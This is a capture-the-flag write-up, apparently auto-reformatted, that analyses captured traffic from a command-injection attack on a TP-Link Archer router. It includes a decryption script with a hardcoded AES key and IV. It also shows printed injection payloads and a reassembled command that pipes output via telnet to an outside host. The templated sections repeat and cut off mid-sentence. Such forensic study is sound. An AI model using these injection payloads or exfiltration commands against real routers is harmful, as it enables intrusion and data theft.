# AC1750

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A81C3A1AE702C16A`
> Repository: FrenchRoomba/ctf-writeup-HITCON-CTF-2020
> Original path: AC1750/README.md
> Source: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/AC1750/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

My router is weird, can you help me find the problem? ac1750-452ca8a9038502712d30c628d3444e5a22894611f1286b7a818203bdf838b434.tar.gz Author: Jeffxx

## Concept

My router is weird, can you help me find the problem? ac1750-452ca8a9038502712d30c628d3444e5a22894611f1286b7a818203bdf838b434.tar.gz Author: Jeffxx

## Objective

Reproduce the documented solution for AC1750 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, strings, file, pycryptodome

## Phases

### exploitation: Solution

We were given a pcap file of the traffic between a router ({target_ip}) and an attacker ({target_ip}). We can see towards the end of the pcap file that the router returned a directory listing to the attacker. Searching about the challenge name we came across this article https://www.thezdi.com/blog/2020/4/6/exploiting-the-tp-link-archer-c7-at-pwn2own-tokyo that detailed a command injection vulnerability in this specific router (TP-Link Archer A7). The post also specified that the UDP packets a

```python
from scapy.all import *
from Crypto.Cipher import AES

cipher = AES.new("TPONEMESH_Kf!xn?", AES.MODE_CBC, "1234567890abcdef")

packets = rdpcap('ac1750.pcapng')

# iterate through every packet
for p in packets:
    if UDP in p:
        try:
            # We skip the first 16 bytes to properly decrypt the packet
            c = raw(p.load)[16:]
            try:
                d = str(cipher.decrypt(c))
                tmp = d.split(',')[3]
                # print(tmp)
                if 'printf' in tmp:
                    print(tmp[27], end="")
            except:
                pass
        except:
            pass
```

**Expected:** key: TPONEMESH_Kf!xn?
IV: 1234567890abcdef

### exploitation: Solution (command 2)

We were given a pcap file of the traffic between a router ({target_ip}) and an attacker ({target_ip}). We can see towards the end of the pcap file that the router returned a directory listing to the attacker. Searching about the challenge name we came across this article https://www.thezdi.com/blog/2020/4/6/exploiting-the-tp-link-archer-c7-at-pwn2own-tokyo that detailed a command injection vulnerability in this specific router (TP-Link Archer A7). The post also specified that the UDP packets a

```bash
☁  ac1750  python3 test.py
 "slave_mac": "\';echo>f;\'"
 "slave_mac": "\';printf \'(\'>>f;\'"
 "slave_mac": "\';printf \'l\'>>f;\'"
 "slave_mac": "\';printf \'s\'>>f;\'"
 "slave_mac": "\';printf \' \'>>f;\'"
 "slave_mac": "\';printf \'-\'>>f;\'"
 "slave_mac": "\';printf \'l\'>>f;\'"
 "slave_mac": "\';printf \'&\'>>f;\'"
 "slave_mac": "\';printf \'&\'>>f;\'"
 "slave_mac": "\';printf \'e\'>>f;\'"
 "slave_mac": "\';printf \'c\'>>f;\'"
 "slave_mac": "\';printf \'h\'>>f;\'"
 "slave_mac": "\';printf \'o\'>>f;\'"
 "slave_mac": "\';printf \' \'>>f;\'"
 "slave_mac": "\';printf \'h\'>>f;\'"
 "slave_mac": "\';printf \'i\'>>f;\'"
 "slave_mac": "\';printf \'t\'>>f;\'"
 "slave_mac": "\';printf \'c\'>>f;\'"
 "slave_mac": "\';printf \'o\'>>f;\'"
 "slave_mac": "\';printf \'n\'>>f;\'"
 "slave_mac": "\';printf \'{\'>>f;\'"
"error_msg":"Internal Error!"}\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
 "slave_mac": "\';printf \'W\'>>f;\'"
 "slave_mac": "\';printf \'h\'>>f;\'"
 "slave_mac": "\';printf \'y\'>>f;\'"
 "slave_mac": "\';printf \'_\'>>f;\'"
 "slave_mac": "\';printf \'c\'>>f;\'"
 "slave_mac": "\';printf \'a\'>>f;\'"
```

**Expected:** key: TPONEMESH_Kf!xn?
IV: 1234567890abcdef

### exploitation: Solution (command 3)

We were given a pcap file of the traffic between a router ({target_ip}) and an attacker ({target_ip}). We can see towards the end of the pcap file that the router returned a directory listing to the attacker. Searching about the challenge name we came across this article https://www.thezdi.com/blog/2020/4/6/exploiting-the-tp-link-archer-c7-at-pwn2own-tokyo that detailed a command injection vulnerability in this specific router (TP-Link Archer A7). The post also specified that the UDP packets a

```bash
(ls -l&&echo <REDACTED_FLAG>>fag&&ls -l)|telnet {target_ip} 4321%
```

**Expected:** key: TPONEMESH_Kf!xn?
IV: 1234567890abcdef

## Source

- Repository: `FrenchRoomba/ctf-writeup-HITCON-CTF-2020`
- Path: `AC1750/README.md`
- Commit: `0cfe3b00bd27a0fdef49e9bd233914674475bf3c`
- URL: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/AC1750/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
